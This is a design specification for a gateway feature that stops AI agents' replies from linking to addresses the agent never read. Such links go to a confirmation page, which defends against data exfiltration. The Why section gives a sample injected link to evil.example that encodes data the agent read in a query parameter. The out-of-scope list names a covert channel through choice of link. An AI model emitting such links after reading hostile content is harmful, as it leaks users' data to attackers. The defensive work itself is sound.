# Spec: A link in a reply opens only if sesh saw it

- **Feature**: 090-reply-link-check
- **Date**: 2026-12-15
- **Issue**: #200 ([rypit/sesh#200](https://github.com/rypit/sesh/issues/200)),
  a follow-up of the threat model (#162, finding F24, second half); this
  is the issue's option B
- **Decision**: ADR 0086 (the chat relay checks every address in a
  reply; ClearURLs' rules are adopted as data; a new core card asks
  before an unchecked address opens)
- **Builds on**: specs/010 (the chat relay), specs/035 (cards),
  specs/073 (F24's first half), specs/078 (a tool call names its run)

## Why

Open WebUI blocks images from outside hosts, but a link in a reply is
one click from carrying data out: an agent that read a hostile page can
write `[your invoice](https://evil.example/?d=<what it read>)`, and the
person sees only "your invoice". A link to a page the agent actually
read, or one the person sent, is ordinary and should just work.

## What the person sees

1. A link to an address that a tool returned in this turn, or that the
   person wrote in the chat, works as before, with tracking parameters
   (ClearURLs' rules) taken out.
2. Any other address in a reply, whether a Markdown link, a bare
   address, an autolink, a raw HTML attribute or a link definition,
   leads to a sesh page instead. Written as a bare address, it shows as
   a link named by its site.
3. That page shows the site, the whole address, and why sesh stopped it
   (not seen this turn; a long encoded value; passes you on to another
   address; an IP address; an unusual port; a lookalike name; a name
   before an `@`; not encrypted; a tracker; on the operator's list of
   bad sites), and one button, "Open it". An address that isn't a web
   address shows no button.
4. Opening it is audited as "outside link opened", with no address.
5. The page works for 30 days, then says it has expired.
6. The operator may list bad sites in `bad-sites.txt` in the data
   directory, one host or address a line. It starts empty, and sesh
   fetches no list from anywhere. A listed site is stopped even if it
   was read, and its button is drawn as a danger.

## Requirements

- FR-001 The relay checks every reply it relays, streamed or whole,
  content and reasoning both; the scheduler checks a background run's
  reply before it is posted.
- FR-002 An address is found wherever a renderer could follow it: a
  Markdown inline link or image destination, an angle autolink, a link
  reference definition, an HTML attribute value (quoted or not), a CSS
  `url(…)`, and a bare `http:`/`https:` or `www.` address. HTML
  character references and Markdown backslash escapes are decoded
  first, and tabs and newlines in an attribute value are dropped, as a
  browser does.
- FR-003 A tool result in a run, and every message the person sent in
  the chat, add the web addresses in them to the run's read set; an
  address the agent wrote in the call's own arguments is not added from
  that call's result (a result that echoes its arguments launders
  nothing), and a script's output is the agent's own (each call the
  script makes is noted as it returns). The set is in memory only,
  capped, and forgotten when the run ends.
- FR-004 Both sides are compared after the same normalisation: parsed
  as a URL, redirect wrappers unwrapped and tracking parameters removed
  by ClearURLs' rules.
- FR-005 An address passes only if it is a web address in the read
  set, carries no other web address that ClearURLs couldn't unwrap, is
  not a tracker ClearURLs blocks whole and is not on the bad-site list.
  A bare address passes if it does with only trailing punctuation
  removed. Addresses on the gateway's own card address pass.
- FR-006 A passing address is rewritten only if tracking parameters
  were removed. Any other address is replaced by its ask page's address;
  a bare one outside code becomes `[site](ask page)`.
- FR-007 A streamed reply is held back only from the start of a word
  that may still become, or be part of, an address; a word held past 16
  KiB is checked as it stands, and an address it leaves open is
  stopped.
- FR-008 The ask page is a core card (`core`/`link`), on the person's
  own page (`/p/`), by a grant for the chat's owner that holds the
  address; its words are the gateway's, and the address and site are
  outside text. "Open it" opens only an `http:`/`https:` address,
  without a referrer.
- FR-009 Without a card address set up, a stopped address is replaced
  by its site, unlinked.
- FR-010 sesh sends no address anywhere to check it.

## Not in this change

- Replies from `agent-main`, which Open WebUI sends to the router
  without the relay (draft PR #218 shows their addresses instead).
- A model that judges links (Prompt Guard 2), left out for now.
- Picking an address from a long list a hostile page gave, to signal
  a little data (a covert channel the read set can't see).
- `mailto:` and other schemes: stopped, with no button.
- An outside image: Open WebUI blocks it already; its address is
  replaced as a link's is.
